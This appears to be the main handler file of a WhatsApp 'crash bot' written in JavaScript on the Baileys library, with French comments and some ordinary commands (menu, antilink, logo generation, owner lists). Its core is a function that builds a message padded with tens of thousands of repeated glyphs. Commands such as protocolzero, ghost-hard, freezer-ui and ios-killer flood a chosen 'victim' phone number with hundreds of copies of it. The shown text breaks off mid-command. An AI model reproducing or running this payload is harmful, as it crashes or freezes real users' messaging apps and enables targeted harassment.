require('./setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("@whiskeysockets/baileys");

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("@whiskeysockets/baileys");

const fs = require('fs')
const path = require('path')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const googleTTS = require('google-tts-api')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('./allfunc/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('./allfunc/exif.js')
const richpic = fs.readFileSync(`./media/image1.jpg`)
const numberEmojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
// At the very top of your index.js or main bot file
const tictactoeGames = {}; // Stores ongoing Tic-Tac-Toe games per chat
const ownername = "DentsuProject"
const hangmanGames = {};   // Stores ongoing Hangman games per chat
const hangmanVisual = [
    "😃🪓______", // 6 attempts left
    "😃🪓__|____",
    "😃🪓__|/___",
    "😃🪓__|/__",
    "😃🪓__|/\\_",
    "😃🪓__|/\\_", 
    "💀 Game Over!" // 0 attempts left
];
const { getSetting, setSetting } = require("./Settings.js")
const groupCache = new Map(); // Cache group metadata

// --- Performance : caches -----------------------------------------------------------------
// Les métadonnées de groupe coûtent un aller-retour réseau par message. On les garde 5 min.
const GROUP_META_TTL = 5 * 60 * 1000;
const groupMetaCache = new Map(); // jid -> { at, data }
async function getGroupMetadata(rich, jid) {
  const hit = groupMetaCache.get(jid);
  if (hit && Date.now() - hit.at < GROUP_META_TTL) return hit.data;
  try {
    const data = await rich.groupMetadata(jid);
    if (data) groupMetaCache.set(jid, { at: Date.now(), data });
    return data;
  } catch (e) {
    return hit ? hit.data : { participants: [], subject: '' };
  }
}

// Une image distante n'est téléchargée qu'une fois, puis servie depuis la mémoire.
const mediaCache = new Map();
async function cachedBuffer(url) {
  if (!url) return null;
  if (mediaCache.has(url)) return mediaCache.get(url);
  const buf = await getBuffer(url);
  if (buf) mediaCache.set(url, buf);
  return buf;
}

// Image du menu : lue sur le disque au premier usage, puis gardée en mémoire.
const MENU_IMAGE_URL = 'https://jpcdn.it/img/dcc687389e919648b33afb64dbdcdbbf.jpg';
let menuImageBuffer = null;
function getMenuImage() {
  if (menuImageBuffer) return menuImageBuffer;
  try { menuImageBuffer = fs.readFileSync(path.join(__dirname, 'media', 'menu.jpg')); } catch (_) {}
  return menuImageBuffer;
}
// ------------------------------------------------------------------------------------------

module.exports = async (rich, m, chatUpdate, store) => {
const { from } = m
try {
      

const body = (
    m.mtype === "conversation" ? m.message?.conversation :
    m.mtype === "extendedTextMessage" ? m.message?.extendedTextMessage?.text :

    m.mtype === "imageMessage" ? m.message?.imageMessage?.caption :
    m.mtype === "videoMessage" ? m.message?.videoMessage?.caption :
    m.mtype === "documentMessage" ? m.message?.documentMessage?.caption || "" :
    m.mtype === "audioMessage" ? m.message?.audioMessage?.caption || "" :
    m.mtype === "stickerMessage" ? m.message?.stickerMessage?.caption || "" :

    m.mtype === "buttonsResponseMessage" ? m.message?.buttonsResponseMessage?.selectedButtonId :
    m.mtype === "listResponseMessage" ? m.message?.listResponseMessage?.singleSelectReply?.selectedRowId :
    m.mtype === "templateButtonReplyMessage" ? m.message?.templateButtonReplyMessage?.selectedId :
    m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg?.nativeFlowResponseMessage?.paramsJson).id :


    m.mtype === "messageContextInfo" ? m.message?.buttonsResponseMessage?.selectedButtonId ||
    m.message?.listResponseMessage?.singleSelectReply?.selectedRowId || m.text :
    m.mtype === "reactionMessage" ? m.message?.reactionMessage?.text :
    m.mtype === "contactMessage" ? m.message?.contactMessage?.displayName :
    m.mtype === "contactsArrayMessage" ? m.message?.contactsArrayMessage?.contacts?.map(c => c.displayName).join(", ") :
    m.mtype === "locationMessage" ? `${m.message?.locationMessage?.degreesLatitude}, ${m.message?.locationMessage?.degreesLongitude}` :
    m.mtype === "liveLocationMessage" ? `${m.message?.liveLocationMessage?.degreesLatitude}, ${m.message?.liveLocationMessage?.degreesLongitude}` :
    m.mtype === "pollCreationMessage" ? m.message?.pollCreationMessage?.name :
    m.mtype === "pollUpdateMessage" ? m.message?.pollUpdateMessage?.name :
    m.mtype === "groupInviteMessage" ? m.message?.groupInviteMessage?.groupJid :

    m.mtype === "viewOnceMessage" ? (m.message?.viewOnceMessage?.message?.imageMessage?.caption ||
                                     m.message?.viewOnceMessage?.message?.videoMessage?.caption ||
                                     "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2" ? (m.message?.viewOnceMessageV2?.message?.imageMessage?.caption ||
                                       m.message?.viewOnceMessageV2?.message?.videoMessage?.caption ||
                                       "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2Extension" ? (m.message?.viewOnceMessageV2Extension?.message?.imageMessage?.caption ||
                                                m.message?.viewOnceMessageV2Extension?.message?.videoMessage?.caption ||
                                                "[Pesan sekali lihat]") :

    m.mtype === "ephemeralMessage" ? (m.message?.ephemeralMessage?.message?.conversation ||
                                      m.message?.ephemeralMessage?.message?.extendedTextMessage?.text ||
                                      "[Pesan sementara]") :

    m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :

    m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :

    ""
);
const prefix = '.'; // Only dot as prefix
let owner = [];
let Premium = [];
try { owner = JSON.parse(fs.readFileSync('./allfunc/owner.json')); } catch (_) {}
try { Premium = JSON.parse(fs.readFileSync('./allfunc/premium.json')); } catch (_) {}
const isCmd = body.startsWith(prefix);
const args = body.slice(prefix.length).trim().split(/ +/); // everything after the dot
const command = args.shift().toLowerCase(); // first word is the command
const text = args.join(" ")
const botNumber = await rich.decodeJid(rich.user.id)
const isCreator = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const isOwner = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const isPremium = [botNumber, ...Premium].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const qtext = args.join(" ")
const q = qtext
const quoted = m.quoted ? m.quoted : m
const from = m.chat
const { spawn: spawn, exec } = require('child_process')
const sender = m.isGroup ? (m.key.participant ? m.key.participant : m.participant) : m.key.remoteJid
const groupMetadata = m.isGroup ? await getGroupMetadata(rich, from) : ''
const participants = m.isGroup ? await groupMetadata.participants : ''
const groupAdmins = m.isGroup ? await getGroupAdmins(participants) : ''
const isBotAdmins = m.isGroup ? groupAdmins.includes(botNumber) : false
const isAdmins = m.isGroup ? groupAdmins.includes(m.sender) : false
const groupName = m.isGroup ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name"
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z')
const mime = (quoted.msg || quoted).mimetype || ''
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
});

const reply = async (text) => rich.sendMessage(m.chat, {
            text,
            contextInfo: {
                mentionedJid: [sender],
                externalAdReply: {
                    title: "⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞",
                    body: pushname,
                    mediaUrl: "hi_word_tech",
                    sourceUrl: "https://whatsapp.com/channel/0029VbC1s7fFnSz1YhZYc01h",
                    thumbnailUrl: "https://jpcdn.it/img/bf06f4bf11aa20fe8068e0ef1ae68f0e.jpg",
                    showAdAttribution: false
                }
            }
        });

// bug un bot ne peut être son ça 

async function VsxBlankNewlaster(rich, target) {
  const message = generateWAMessageFromContent(target, proto.Message.fromObject({
    
    newsletterAdminInviteMessage: {
      newsletterJid: "1234567890@newsletter",
      newsletterName: "ꦾ" + "ꦽ".repeat(30000),
      jpegThumbnail: Buffer.alloc(10),
      caption:"ꦾ" + "ꦽ".repeat(30000),
      inviteExpiration: Math.floor(Date.now() / 1000) + (7 * 24 * 60 * 60),

      inviteMessage: "Hi bro it's me from natsu"
    },

    contextInfo: {
      mentionedJid: [
        "0@s.whatsapp.net"
      ],
      forwardingScore: 1,
      isForwarded: true,
      businessMessageForwardInfo: {
        businessOwnerJid: "242068586731@s.whatsapp.net"
      },
      externalAdReply: {
        title: "ꦽ".repeat(30000),
        body: "ꦾ".repeat(30000),
        thumbnail: Buffer.alloc(10),
        mediaType: 1,
        renderLargerThumbnail: false,
        showAdAttribution: true,
      }
    }

  }), { userJid: rich.user.id })

  await rich.relayMessage(target, message.message, { messageId: message.key.id })
}

// fin by freecode
  
async function sendImage(imageUrl, caption) {
  return rich.sendMessage(m.chat, {
    image: { url: imageUrl },
    caption,
    contextInfo: {
      forwardingScore: 9,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363423640959729@newsletter",
        newsletterName: "𝙸𝙼 𝚈𝙾𝚄𝚁 𝚂𝙴𝙽𝚂𝙴𝙸",
      }
    }
  }, { quoted: m });
}
const more = String.fromCharCode(8206);
const readMore = more.repeat(4001);
const Richie = "DentsuProject";
if (!rich.public) {
if (!isCreator) return
}
const example = (teks) => {
return `Usage : *${prefix+command}* ${teks}`
}

let antilinkStatus = {};
if (!global.banned) global.banned = {} // stores banned users JIDs
if (getSetting(m.sender, "autobio", false)) {
    rich.updateProfileStatus(`dentsu bug V37.8 est en ligne`).catch(_ => _)
}

if (isCmd)  {
    console.log(chalk.black(chalk.bgWhite('[dentsu bug V37.8]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(body || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
}

if (getSetting(m.chat, "antilink", false) && m.isGroup) {
    let linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text)) {
        if (isAdmins || isCreator) return;
        await rich.sendMessage(m.chat, { text: `🚫 *I don t Need your!* \n@${m.sender.split("@")[0]} fuc?k Link here.`, mentions: [m.sender] }, { quoted: m });
        try {
            await rich.sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.key.id, participant: m.key.participant } });
        } catch (e) {
            console.log("Failed to delete or kick:", e);
        }
    }
}

if (getSetting(m.chat, "autoTyping", false)) {
    rich.sendPresenceUpdate('composing', from)
}

if (m.message) {
    console.log(chalk.hex('#3498db')(`message " ${m.message} "  from ${pushname} id ${m.isGroup ? `group ${groupMetadata.subject}` : 'private chat'}`));
}

//===============================================
  
async function doneress () {
  if (!text) throw "Done Response"
  let pepec = args[0].replace(/[^0-9]/g, "")
  let thumbnailUrl = "https://jpcdn.it/img/bf06f4bf11aa20fe8068e0ef1ae68f0e.jpg"
  let ressdone = `
╔═━━━━━━━━━◈━━━━━━━━━═╗
│ ─( P҇r҇o҇c҇e҇s҇s҇ A҇c҇t҇i҇v҇e҇d҇ S҇e҇n҇d ҇🦠 )─
│
│⪼ T̶y̶p̶e̶ B̶u̶g̶ : *${command}*
│⪼ V̶i̶c̶t̶i̶m̶s̶ : *${pepec}*
╚═━━━━━━━━━◈━━━━━━━━━═╝
Y̶o̶ R̶i̶s̶q̶u̶e̶ B̶a̶n̶ , P̶a̶u̶s̶e̶ 5 M̶i̶n̶ 🫂
` 
  
  rich.sendMessage(m.chat, {
    video: {
      url: 'https://files.catbox.moe/mb7r76.mp4'
    },
    caption: ressdone,
    gifPlayback: true, 
    contextInfo: {
      mentionedJid: [m.sender],
      externalAdReply: {
        showAdAttribution: false,
        title: '⃟ ⃟🩸D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞',
        body: '𝒄𝒓𝒂𝒔𝒉 𝒇𝒓𝒐𝒎 𝒄𝒐𝒏𝒈𝒐𝒃 𝒃𝒓𝒐',
        thumbnailUrl: 'https://jpcdn.it/img/bf06f4bf11aa20fe8068e0ef1ae68f0e.jpg',
        sourceUrl: 'https://whatsapp.com/channel/0029VbC1s7fFnSz1YhZYc01h',
        mediaType: 1, 
        renderLargerThumbnail: false
      },
      forwardedNewsletterMessageInfo: {
        newsletterJid: '120363423640959729@newsletter',
        newsletterName: '𝒄𝒓𝒂𝒔𝒉 𝒇𝒓𝒐𝒎 𝒄𝒐𝒏𝒈𝒐𝒃 𝒃𝒓𝒐',
        serverMessageId: -1
      }
    },
    headerType: 4,
    viewOnce: false
  }, { quoted: m });
  }
  
//============================================


switch(command) {
case 'bug':
case 'allmenu':
case 'bugmenu':
case 'menu': {
    
    // L'image est déjà sur le disque : plus de téléchargement à chaque .menu.
    // La réaction et l'image partent en même temps au lieu de s'attendre.
    const menuImage = getMenuImage() || await cachedBuffer(MENU_IMAGE_URL).catch(() => null);
    const reactPromise = rich.sendMessage(m.chat, { react: { text: '🦠', key: m.key } }).catch(() => {});
    

    const menuText = `
> ( 🩸 )  *${m.pushName}*  

╔═━━━━━━━━━◈━━━━━━━━━━═╗
  \`▓█ を送信で🔥きは 私は █▓\`
╚═━━━━━━━━━◈━━━━━━━━━━═╝
┃ Developer : Natsu Tech
┃ Version : 3.9.0
┃ BotName :  ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞ 
┃ Status : BotBugFree ¿?
┃ Mode : ${rich.public ? 'Public ' : 'Self'}
┃ Action : ẉ.dev/NatsuorDentsu
◥◣
╔═━━━━━━━━━◈━━━━━━━━━━═╗
     \`𖣘 𝘽𝙐𝙂 𝙈𝙀𝙉𝙐 𖣘\`
╚═━━━━━━━━━◈━━━━━━━━━━═╝
◥◣
┃◣◥ ¿ freezer-ui
┃◣◥ ¿ delayghost
┃◣◥ ¿ ghost-hard
┃◣◥ ¿ blank-ish
┃◣◥ ¿ protocolzero
┃◣◥ ¿ ios-killer
┃◣◥ ¿ nightmare
┃◣◥ ¿ ios-crash
┃◣◥ ¿ ghostuis
┃◣◥ ¿ ☺️
┃◣◥ ¿ 🥲
╔═━━━━━━━━━◈━━━━━━━━━━═╗
\`𖣘 𝙊𝙒𝙉𝙀𝙍 ¿? 𝗚𝗥𝗢𝗨𝗣 𝙈𝙀𝙉𝙐 𖣘\`
╚═━━━━━━━━━◈━━━━━━━━━━═╝  
◥◣
┃◣◥ ¿ addprem
┃◣◥ ¿ addown
┃◣◥ ¿ delprem
┃◣◥ ¿ delown
┃◣◥ ¿ public 
┃◣◥ ¿ private/self
┃◣◥ ¿ antilink on/off
┃◣◥ ¿ hidetag/tag
┃◣◥ ¿ cekidch/idch
┃◣◥ ¿ owner
┃◣◥ ¿ hijack
┃◣◥ ¿ logo
┃◣◥ ¿ photoai
╔═━━━━━━━━━◈━━━━━━━━━━═╗
   \`𖣘 𝗖𝗢𝗡𝗡𝗘𝗖𝗧  𝙈𝙀𝙉𝙐 𖣘\`
╚═━━━━━━━━━◈━━━━━━━━━━═╝
◥◣
┃◣◥ ¿ pair
┃◣◥ ¿ bot
┃◣◥ ¿ connect 
╔═━━━━━━━━━◈━━━━━━━━━━═╗
> B҇y҇ N҇a҇t҇s҇u҇ s҇ P҇r҇o҇j҇e҇c҇t҇ b҇u҇g҇ a҇l҇l҇ f҇o҇r҇ y҇o҇u҇
╚═━━━━━━━━━◈━━━━━━━━━━═╝
 `;

    const fakeSystem = {
        key: {
            remoteJid: "status@broadcast",
            fromMe: false,
            id: "FakeID12345",
            participant: "0@s.whatsapp.net"
        },
        message: {
            conversation: "🛒 99999999 articles                       DentsuCrash"
        }
    };

    // Send the menu image with the caption
    await rich.sendMessage(from, menuImage
        ? { image: menuImage, caption: menuText }
        : { text: menuText }, { quoted: fakeSystem });
    await reactPromise;
}
break;

// 🔹 Anti-Link
case "antilink": {
    if (!isAdmins && !isCreator) return m.reply("Seuls les administrateurs peuvent activer/désactiver l'anti-lien.");
    if (!args[0]) return m.reply("Utilisation : .antilink on/off");
    if (!m.isGroup) return m.reply("Cette commande fonctionne uniquement dans les groupes.");

    if (args[0].toLowerCase() === "on") {
        setSetting(m.chat, "antilink", true);
        m.reply("🛡️ Anti-lien activé pour ce groupe.");
    } else if (args[0].toLowerCase() === "off") {
        setSetting(m.chat, "antilink", false);
        m.reply("🚫 Anti-lien désactivé pour ce groupe.");
    } else m.reply("Utilisation : .antilink on/off");
}
break;

// connexion depuis WhatsAp 

case "connect": 
case "bot": 
case "pair": {
await rich.sendMessage(m.chat, {react: {text: '🦠', key: m.key}})  
  if (!q) return reply(`*Format non supporté.*
Format : .bot 242xxxxxxx`);

  const target = text.split("|")[0];
  const sjid = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : target.replace(/[^0-9]/g,'') + "@s.whatsapp.net";

  var contactInfo = await rich.onWhatsApp(sjid);
  if (contactInfo.length === 0) {
    return reply("Ce numéro n'est pas enregistré sur WhatsApp.");
  }

  const startpairing = require('./pair.js'); // déjà en cache après le 1er appel
  await startpairing(sjid);
  await sleep(4000);

  const cu = fs.readFileSync(path.join(__dirname, 'richstore', 'pairing', 'pairing.json'), 'utf-8');
  const cuObj = JSON.parse(cu);

  // Send just the code first
  await rich.sendMessage(from, { text: `${cuObj.code}` }, { quoted: m });

  // Send the instructions next
  const instructions = `
*[🖇️ Code de connexion généré]*

\`Enter this code to connect\`

🔥 Code : ${cuObj.code}

  dentsu bug - V37.8`;

  await rich.sendMessage(from, { text: instructions }, { quoted: m });
  }
break;

case 'photoai': {
    if (!text) return reply(`Exemple : ${prefix + command} coucher de soleil sur l'océan`);
    try {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(text)}?width=512&height=512&nologo=true`;
        await rich.sendMessage(m.chat, { image: { url }, caption: `🎨 *Photo AI*\nPrompt: ${text}` }, { quoted: m });
    } catch (e) { reply(`Photo AI Error: ${e.message}`); }
}
break;

case 'addown':
case 'addprem': {
    if (!isCreator) return reply("Désolé, seul le propriétaire peut utiliser cette commande.");
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    // .addown alimente owner.json, .addprem alimente premium.json : deux droits distincts.
    const file = command === 'addown' ? './allfunc/owner.json' : './allfunc/premium.json';
    const sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    if (!sudo.includes(num)) {
        sudo.push(num);
        fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
        reply(`*✅ @${num} a été ajouté à la liste ${command === 'addown' ? 'owner' : 'premium'} !*`);
    } else {
        reply(`⚠️ @${num} est déjà dans la liste !`);
    }
}
break;

case 'delown':
case 'delprem': {
    if (!isCreator) return reply("Désolé, seul le propriétaire peut utiliser cette commande.");
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    const file = command === 'delown' ? './allfunc/owner.json' : './allfunc/premium.json';
    let sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    sudo = sudo.filter(v => v !== num);
    fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
    reply(`*✅ @${num} a été retiré de la liste ${command === 'delown' ? 'owner' : 'premium'} !*`);
}
break;


// public ou privé 

case "public": {
    if (!isCreator) return m.reply("Réservé au propriétaire.");
    setSetting("bot", "mode", "public");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'public' })); } catch (_) {}
    rich.public = true;
    m.reply("✅   dentsu bug - V37.8 *Mode PUBLIC activé*.");
}
break;

case "private":
case "self": {
    if (!isCreator) return m.reply("Réservé au propriétaire.");
    setSetting("bot", "mode", "self");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'self' })); } catch (_) {}
    rich.public = false;
    m.reply("🔒   dentsu bug - V37.8 *Mode PRIVÉ activé*.");
}
break;

// tag ou hidetag mode 

case "tag": 
case "hidetag": {
  if (!isCreator) return reply("Réservé au propriétaire.");
  const groupMetadata = await rich.groupMetadata(m.chat);
  const participants = groupMetadata.participants;
  
  rich.sendMessage(m.chat, {
    text: q || '',
    mentions: participants.map(a => a.id)
  }, { quoted: m });
}
break;

// isch

case "cekidch": 
case 'idch': {
if (!text) return reply("Exemple : .idch lien_chaine")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Lien de chaîne invalide.")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await rich.newsletterMetadata("invite", result)
let teks = `
* *ID :* ${res.id}
* *Name :* ${res.name}
* *Follower:* ${res.subscribers}
* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "Verified" : "No"}
`
return reply(teks)
}
    break;
    
    // ▫️ /sandsummer - Write in sand summer beach
case "logo": {
    if (args.length < 1) {
        return rich.sendMessage(from, { text: "❌ Please provide text!\nExample: .logo Natsu Tech " }, { quoted: m });
    }
    let text = args.join(" ");
    try {
        let url = `https://apis.prexzyvilla.site/sandsummer?text=${encodeURIComponent(text)}`;
        await rich.sendMessage(from, { image: { url }, caption: `🏝️ Sand logo Text Generated for: ${text}` }, { quoted: m });
    } catch (e) {
        console.error(e);
        await rich.sendMessage(from, { text: "⚠️ Error generating Sand logo Text." }, { quoted: m });
    }
}
break;

    
    // 🔹 Owner case
case 'owner': {
   let vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:My Owner\nTEL;type=CELL;type=VOICE;waid=+242053323191:+242053323191\nEND:VCARD`
   await rich.sendMessage(m.chat, { contacts: { displayName: "Owner", contacts: [{ vcard }] }}, { quoted: m })
}
break;

    // 🔹 Bug
    
case "☺️": 
case "protocolzero": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   

   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "blank-ish": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
  
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ghost-hard": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`*Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "delayghost": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "🥲": 
case "freezer-ui": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ios-killer": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
  
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "nightmare": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
